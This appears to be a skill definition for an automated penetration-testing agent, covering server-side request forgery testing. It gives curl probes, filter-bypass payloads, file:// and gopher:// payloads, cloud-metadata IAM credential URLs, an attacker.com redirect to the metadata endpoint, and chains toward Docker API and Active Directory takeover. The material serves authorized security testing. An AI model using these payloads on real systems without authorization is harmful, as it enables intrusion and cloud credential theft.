---
skill_id: skill.family.ssrf
name: Server-Side Request Forgery (SSRF)
version: 1.2.0
category: vulnerability_testing
family_id: ssrf
phase_ids:
- P04
- P11
- P13
- P16
status: approved
supported_target_types:
- url
- subdomain
- domain
risk_level: high
noise_level: medium
requires_authorization: true
required_tools:
- nuclei-ssrf
optional_tools:
- interactsh-client
- wapiti
- ffuf
fallback_tools:
- interactsh-client
- wapiti
evidence_required:
- request_response_pair
- validation_signal
- oob_callback
exit_criteria:
  minimum_tools_attempted: 1
  minimum_evidence_items: 1
  validator_required: true
retry_policy:
  max_attempts: 2
  change_payload_on_retry: true
attack_chain_opportunities: []
allowed_execution_modes:
- safe_validation
- controlled_pentest
safety_rules:
  destructive_payloads_allowed: false
  scope_guard_required: true
smell_rules:
- id: ssrf-url-param-smell
  when_text: '[?&](url|uri|target|dest|redirect|callback|webhook|feed|host|site|path|domain)=https?%3A|[?&](url|uri|target|dest|callback|webhook)=https?://'
  tool: nuclei-ssrf
  target_kind: url
  max_items: 1
  note: Parâmetro de URL remota observado — vetor clássico de SSRF, validar com templates
legacy_skill_ids:
- skill.vuln.ssrf
aliases:
- ssrf
- server side request forgery
- server-side request forgery
- blind ssrf
source_report_ids: []
changelog:
- version: 1.2.0
  date: '2026-11-24'
  change: smell_rules no frontmatter — padrão observado (parâmetro de URL remota) dispara follow-up nuclei-ssrf via opportunity_engine
  requires_human_review: false
- version: 1.0.0
  date: '2026-11-24'
  change: Unificação na família canônica ssrf (skill.family.*), derivada de test_families.py
  requires_human_review: false
---
# Objective

Server-Side Request Forgery (SSRF) — Interação out-of-band do servidor com host controlado / acesso a metadados internos.

Família canônica `ssrf` (registro: `backend/app/services/test_families.py`).
IDs legados que creditam esta família: `skill.vuln.ssrf`.

# When To Use

- Fase(s) primária(s): P11
- Fases relacionadas: P04, P11, P13, P16
- Gatilhos/aliases: ssrf, server side request forgery, server-side request forgery, blind ssrf

# Preconditions

- Superfície correspondente descoberta nas fases de recon (P01–P09)
- Autorização de teste ativo conforme `safety_rules`
- Ferramentas da família disponíveis no runner: `nuclei-ssrf`

# Execution Strategy

1. blind SSRF: parâmetro de URL/callback recebe interactsh host; DNS+HTTP callback = prova
2. bypass de allowlist: user@host, host#fragment, decimal/hex IP, redirect hopping

# Tool Mapping

| Tool | Purpose | When |
|------|---------|------|
| nuclei-ssrf | templates SSRF | stage 1 |
| interactsh-client | OOB confirma blind SSRF | stage 2 |

# Payload Candidates

- `http://169.254.169.254/latest/meta-data/`
- `http://127.0.0.1/`
- `http://[::1]/`

# Expected Evidence

| Evidence Type | Description | Required |
|--------------|-------------|---------|
- strong: callback OOB originado do servidor
- strong: resposta de metadata cloud (com dados redigidos)
- weak: timeout diferencial isolado

Política de evidência: ssrf: sem OOB ou conteúdo interno = hypothesis

# Validation Logic

- **Sinal de confirmação**: Interação out-of-band do servidor com host controlado / acesso a metadados internos.
- **Método seguro**: Confirmar fetch interno via OOB — sem exfiltrar dados internos.
- **Ferramentas de confirmação**: `nuclei-ssrf`, `interactsh-client`

Status: `validated` somente com o sinal forte; evidência fraca = `candidate`;
ausência de superfície = `not_applicable` (nunca silêncio).

# Retry Strategy

- Tentativa 1: ferramenta primária da família
- Tentativa 2: fallback com encoding/payload alternativo (ver pack operacional)

# Post-Execution Updates

```json
{
  "cross_phase_memory.ssrf": ["<achados da família>"],
  "phase_ledger.<fase>.status": "completed|partial|blocked",
  "family": "ssrf"
}
```

# Changelog

### 1.1.0
- Consolidado o conteúdo detalhado das skills legadas (skill.vuln.ssrf) nesta família.

### 1.0.0
- Source: unificação de nomenclatura (skill.family.*) — registro canônico de famílias
- Approved by: platform
- Approved at: 2026-11-24T00:00:00Z

## Técnicas Detalhadas (Consolidado das Skills Legadas)

### skill.vuln.ssrf — Server-Side Request Forgery Testing

> Fonte: `skills/vulnerability_testing/ssrf.md` (superseded_by skill.family.ssrf)

### Objective

Identify Server-Side Request Forgery vulnerabilities where an attacker can make the server issue HTTP requests to internal resources. Confirm SSRF via Out-of-Band (OOB) callbacks using interactsh. Beyond OOB confirmation, probe for internal service access (cloud metadata, Redis, Elasticsearch) only with explicit authorization.

### When To Use

Select this skill when:
- `cross_phase_memory.parameters` contains URL/redirect/proxy parameters from P04
- Active hypotheses include `ssrf_candidate_parameter` or `url_parameter_found`
- Phase P13 is the current `current_pentest_phase_id`
- Target accepts URLs as input: webhook configs, image fetchers, PDF generators, preview features, video converters, file importers
- SVG/DOCX/XLSX upload features (these can contain external entity references that trigger SSRF)
- Reports mention "fetch URL", "remote_attachment_url", "notify_url", "webhook_url", "import_url"

### Preconditions

- URL-type parameters from P04 parameter discovery
- interactsh server accessible for OOB callback
- Authorization explicitly includes SSRF testing
- Do NOT probe internal RFC-1918 ranges without explicit authorization

### Offensive Reasoning

SSRF gives an attacker the target server as a network proxy. A pentester thinks:

- "Does the `url=` parameter fetch remote content? I can point it at my OOB server to confirm SSRF."
- "If SSRF confirmed, can I reach `169.254.169.254` (AWS/GCP/Azure metadata)? That's credential exfil."
- "Is the app running on AWS Lambda/EC2 with an attached IAM role? SSRF → metadata → IAM creds."
- "Can I reach internal services: Redis on 6379, Elasticsearch on 9200, Consul on 8500?"
- "Does the app follow redirects? I can use a redirect chain to bypass IP-based SSRF filters."
- "Is IPv6 IPv4-mapped address (`::ffff:127.0.0.1`) checked against the IPv4 blocklist?"
- "Does the NAT64 prefix `64:ff9b:1::/48` bypass IPv4 SSRF filters?"
- "Can DNS rebinding flip the resolved IP from allowed to internal after the allowlist check?"

Common HackerOne SSRF patterns (TOPSSRF):
- **Image/file upload SSRF**: Upload an SVG with `<image href="http://OOB_HOST/">` → server fetches it.
- **Video converter SSRF**: FFmpeg HLS processing fetches attacker-controlled `.m3u8` → can include internal URLs.
- **Webhook SSRF**: Webhook URL field points to internal service.
- **PDF/report generator SSRF**: HTML-to-PDF converters fetch referenced URLs.
- **OAuth SSRF**: `redirect_uri` or `jwks_uri` parameter points to internal endpoint.
- **IPv6 mapped address bypass**: `http://[::ffff:127.0.0.1]/` bypasses IPv4-based blocklists.
- **NAT64 bypass**: `http://[64:ff9b:1::7f00:1]/` (NAT64 prefix + 127.0.0.1) bypasses IPv4 blocklists.
- **Trailing dot bypass**: `http://169.254.169.254./latest/meta-data/` — some parsers handle trailing dot differently.
- **Double bracket bypass**: `http://[[169.254.169.254]]/` — some URL parsers strip outer brackets.
- **Redirect chain**: Attacker server returns `301 http://169.254.169.254/` → if server follows redirects, filters bypass.

### Execution Strategy

**HOW to set up interactsh for OOB confirmation:**
```bash
### Start interactsh client to get a unique OOB hostname
interactsh-client -server https://interact.sh
### Example output: abcdef1234567890.interact.sh
### Use this as your OOB_HOST in all payloads

### Alternative: use your own interactsh server
interactsh-client -server https://your-interactsh.com
```

**HOW to test basic SSRF:**
```bash
OOB_HOST="YOUR_UNIQUE_HOST.interact.sh"

### Test 1: Direct URL parameter
curl -s -X POST "https://target.com/api/preview" \
  -H "Authorization: Bearer TOKEN" \
  -H "Content-Type: application/json" \
  -d "{\"url\": \"http://${OOB_HOST}/ssrf-test\"}" \
  -w "\n--- STATUS: %{http_code} ---\n"
### Wait for interactsh to show DNS + HTTP hit

### Test 2: SSRF in file upload (SVG)
cat > /tmp/ssrf_test.svg << EOF
<?xml version="1.0"?>
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink">
  <image href="http://${OOB_HOST}/svg-ssrf" width="100" height="100"/>
</svg>
EOF
curl -s -X POST "https://target.com/upload" \
  -F "file=@/tmp/ssrf_test.svg"

### Test 3: Protocol variations
for proto in "http" "https" "ftp" "file" "dict" "gopher"; do
  curl -s -o /dev/null -w "%{http_code}" \
    "https://target.com/api/fetch?url=${proto}://${OOB_HOST}/proto-test" &
done
wait
```

**HOW to test IP bypass filters:**
```bash
### If basic http://OOB_HOST works but 127.0.0.1 is blocked, try these bypasses
### (Only test internal IPs if explicitly authorized for internal probing)

### IPv4 obfuscation
curl -s "https://target.com/api/fetch?url=http://2130706433/"  # decimal 127.0.0.1
curl -s "https://target.com/api/fetch?url=http://0x7f000001/"  # hex 127.0.0.1
curl -s "https://target.com/api/fetch?url=http://127.1/"       # short form
curl -s "https://target.com/api/fetch?url=http://127.0.0.1.nip.io/"  # DNS to 127.0.0.1

### IPv6 bypass
curl -s "https://target.com/api/fetch?url=http://[::1]/"           # IPv6 localhost
curl -s "https://target.com/api/fetch?url=http://[::ffff:127.0.0.1]/" # IPv4-mapped
curl -s "https://target.com/api/fetch?url=http://[64:ff9b:1::7f00:1]/" # NAT64

### Trailing dot (some parsers)
curl -s "https://target.com/api/fetch?url=http://169.254.169.254./"

### URL encoding
curl -s "https://target.com/api/fetch?url=http://169%2e254%2e169%2e254/"

### Redirect bypass (attacker-controlled server redirects to internal IP)
### Serve this on your attacker server: return "301 http://169.254.169.254/"
curl -s "https://target.com/api/fetch?url=http://attacker.com/redirect-to-metadata"
```

**HOW to use interactsh to confirm blind SSRF:**
```bash
### After sending the SSRF payload, check interactsh for hits
### DNS hit: server resolved your OOB hostname
### HTTP hit: server made an HTTP request to your OOB hostname

### interactsh-client output example:
### [INF] 2026-05-20 12:00:00 DNS Interaction from: 1.2.3.4
### [INF] 2026-05-20 12:00:01 HTTP Interaction from: 1.2.3.4 /ssrf-test

### DNS hit only = blind SSRF (DNS-only, server may block HTTP egress)
### HTTP hit = full blind SSRF (server makes HTTP requests)
### Response body returned = full SSRF (server returns internal content to you)
```

**HOW to classify SSRF type:**
- **Blind SSRF (DNS-only)**: interactsh shows DNS lookup but no HTTP hit. Server resolves but doesn't fetch.
- **Blind SSRF (HTTP OOB)**: interactsh shows both DNS + HTTP. Server fetches but doesn't return body.
- **Semi-blind SSRF**: Server fetches and returns response metadata (status code, content-type, size) but not full body.
- **Full SSRF**: Server fetches and returns full response body to attacker.

### Tool Mapping

| Tool | Purpose | When |
|------|---------|------|
| interactsh | OOB callback server for SSRF confirmation | Always (confirmation) |
| ffuf | Parameter-level SSRF fuzzing | For URL parameter injection |
| curl | Manual SSRF probe verification | Confirm hits manually |
| wapiti | Passive scanner for SSRF patterns | Fallback |

### Payload Candidates

OOB confirmation payloads:
```
http://{{OOB_HOST}}/ssrf-test
https://{{OOB_HOST}}/ssrf-test
```

IP bypass payloads (use only with authorization for internal probing):
```
http://127.0.0.1:80/
http://localhost/
http://0.0.0.0/
http://2130706433/ (decimal 127.0.0.1)
http://0x7f000001/ (hex 127.0.0.1)
http://127.1/ (short form)
http://[::1]/ (IPv6 localhost)
http://[::ffff:127.0.0.1]/ (IPv4-mapped IPv6)
http://[64:ff9b:1::7f00:1]/ (NAT64)
http://169.254.169.254./ (trailing dot)
```

Protocol alternatives:
```
file:///etc/passwd
dict://localhost:6379/info
gopher://localhost:6379/_INFO
```

Cloud metadata (only with explicit authorization):
```
http://169.254.169.254/latest/meta-data/          (AWS EC2)
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://metadata.google.internal/computeMetadata/v1/ (GCP — needs Metadata-Flavor: Google header)
http://169.254.169.254/metadata/instance?api-version=2021-02-01 (Azure)
```

### MCP Execution Requirements

```json
{
  "mcp_request_id": "mcp_P13_interactsh",
  "phase_id": "P13",
  "skill_id": "skill.vuln.ssrf",
  "tool_name": "interactsh",
  "profile": "interactsh_oob",
  "target": "{{ssrf_candidate_url}}",
  "arguments": {
    "payload_param": "{{ssrf_parameter_name}}",
    "timeout": 30,
    "protocols": ["http", "dns"]
  },
  "expected_evidence": ["oob_callback_received", "ssrf_parameter_confirmed"]
}
```

### Expected Evidence

| Evidence Type | Description | Required | HOW to collect |
|--------------|-------------|---------|----------------|
| `oob_callback_received` | Interactsh callback log (DNS + HTTP hit) | Yes | interactsh-client output showing source IP and path |
| `ssrf_parameter_confirmed` | Parameter name + payload that triggered SSRF | Yes | curl command + interactsh log timestamp correlation |
| `ssrf_type` | blind-dns / blind-http / semi-blind / full | Yes | Based on what interactsh shows and what server returns |
| `bypass_technique_used` | Which IP/protocol bypass worked | If filter detected | Specific variant that succeeded |
| `internal_service_response` | Response from internal service (if full SSRF authorized) | If authorized | Response body from internal endpoint |
| `cloud_metadata_accessible` | Cloud metadata endpoint reachable | If authorized | Response snippet (redacted) |
| `interactsh_log`: | Raw interactsh interaction log entry | Yes | Copy from interactsh-client terminal output |

**HOW to correlate the SSRF trigger with the OOB hit:**
- Generate a unique OOB subdomain per test: `test1.YOURHOST.interact.sh`, `test2.YOURHOST.interact.sh`
- Note the timestamp of the request.
- Match it with the interactsh DNS/HTTP interaction timestamp.
- This proves the specific request caused the callback.

### Validation Logic

**HOW to validate — step by step:**

1. **Generate unique OOB host**: `interactsh-client` → get unique hostname.
2. **Send SSRF payload**: Inject OOB hostname into the URL parameter.
3. **Wait for OOB callback**: Monitor interactsh-client output for DNS/HTTP interaction.
4. **Confirm correlation**: Request timestamp matches OOB interaction timestamp.
5. **Classify SSRF type**: DNS-only, HTTP OOB, or full response returned.
6. **Run negative control**: Send a known-blocked URL (e.g., your own server but with a different unique path) — if no OOB hit, the parameter is not triggering fetches.

Status decisions:
- `validated`: OOB callback (DNS + HTTP) received from the target server's IP. DNS-only = partial; HTTP = validated blind SSRF.
- `partial`: DNS callback only (server resolves but doesn't make HTTP request), OR URL parameter accepts external input but no OOB callback received (possible egress blocking or false trigger).
- `inconclusive`: No OOB callback received, parameter may not trigger server-side fetches.
- `blocked`: interactsh unavailable; internal IP probing not authorized; scope excludes SSRF.

### Retry Strategy

Attempt 1: Standard HTTP payload with interactsh OOB

Attempt 2 (filter detected — no OOB hit):
- Try IP obfuscation: decimal, hex, short-form
- Switch protocol to HTTPS, then try redirect bypass
- Try file:// or gopher:// to test non-HTTP protocols
- Try IPv6 variants: `[::1]`, `[::ffff:127.0.0.1]`, NAT64
- Log: "ssrf_filter_detected, ip_obfuscation_tried"

Attempt 3 (still blocked):
- Try DNS rebinding via specialized service (requires human review)
- Try SVG/DOCX file upload as delivery vector instead of URL parameter
- Log: "ssrf_strict_filter, file_upload_vector_tried"

#### reddelexc Techniques (2.1.0)

##### File/Media Processing SSRF (Dropbox Google Drive $17.5k, GitLab $10k)
Many SSRF vulnerabilities live in file/media import features, not just URL parameters:
- Image URL import → convert/resize service fetches attacker URL
- DOCX/XLSX remote template embedding (OLE object with external URL)
- Video thumbnail generation (ffmpeg fetches remote file)
- PDF renderer fetching background-image CSS

##### Portainer/Docker API SSRF Pattern
If the app exposes an internal Portainer (port 9000) or Docker API (port 2375):
```bash
### Test if SSRF reaches internal Docker API
curl -sS 'https://target.com/fetch?url=http://127.0.0.1:2375/v1.40/info'
### Expected: JSON with Docker daemon info → unauthenticated Docker access
```
Impact: pull/push images, inspect running containers, extract environment variables.

##### Exchange Server SSRF → Root (Shopify pattern)
When SSRF reaches an internal Exchange / mail server:
1. SSRF to `http://exchange.internal/ews/exchange.asmx` → confirm XML response.
2. NTLM relay from Exchange → Domain Admin credential capture.
3. Full AD takeover from a single SSRF parameter.

##### Blind SSRF via Preview/Link API
`preview_link` or `unfurl_url` API parameters in messaging/collaboration apps.
```bash
curl -X POST 'https://target.com/api/preview'   -H 'Content-Type: application/json'   -d '{"url": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"}'
```

### Chaining Opportunities

| Signal | Creates Hypothesis | Feeds Skill |
|--------|-------------------|------------|
| SSRF confirmed + AWS/GCP/Azure environment | `cloud_metadata_credential_exfil` | (requires explicit authorization) |
| SSRF reaches internal Redis 6379 | `ssrf_to_redis_rce` | `vulnerability_testing/auth_bypass.md` |
| SSRF reaches Elasticsearch 9200 | `internal_db_accessible` | `vulnerability_testing/auth_bypass.md` |
| Full SSRF (response returned) | `ssrf_to_internal_recon` | `reconnaissance/port_service_discovery.md` |
| `file://` works | `lfi_via_ssrf` | `vulnerability_testing/path_traversal.md` |
| SVG upload triggers SSRF | `file_upload_ssrf_chain` | `vulnerability_testing/xxe.md` |

### Post-Execution Updates

```json
{
  "vulnerabilidades_encontradas": ["<SSRF finding with parameter, payload, evidence>"],
  "cross_phase_memory.ssrf_findings": ["<injectable URL+param pairs>"],
  "active_hypotheses": ["<per chaining signal>"],
  "attack_paths": ["<if cloud metadata or internal service accessible>"],
  "phase_ledger.P13.status": "completed|partial|blocked",
  "phase_ledger.P13.evidence_ids": ["<evidence_id>"],
  "pentest_phase_index": 13
}
```

#### Changelog

##### 2.1.0
- Source: reddelexc/hackerone-reports
- Change type: technique_enrichment
- Added: file/media processing SSRF vectors, Docker API SSRF, Exchange → root chain, blind SSRF via preview API from reddelexc TOPSSRF.
- Approved by: human_review
- Approved at: 2026-05-25T00:00:00Z

##### 2.0.0
- Source: hackerone-tops-reports-2026-05-20
- Change type: major_improvement
- Added learning: IPv6 mapped address bypass, NAT64 prefix, DNS rebinding, SVG/FFmpeg/webhook/PDF delivery vectors, redirect chain bypass, blind vs full SSRF classification from TOPSSRF.
- Added: interactsh setup HOW-TO, bypass payload catalog with commands, SSRF type classification, OOB correlation methodology.
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z
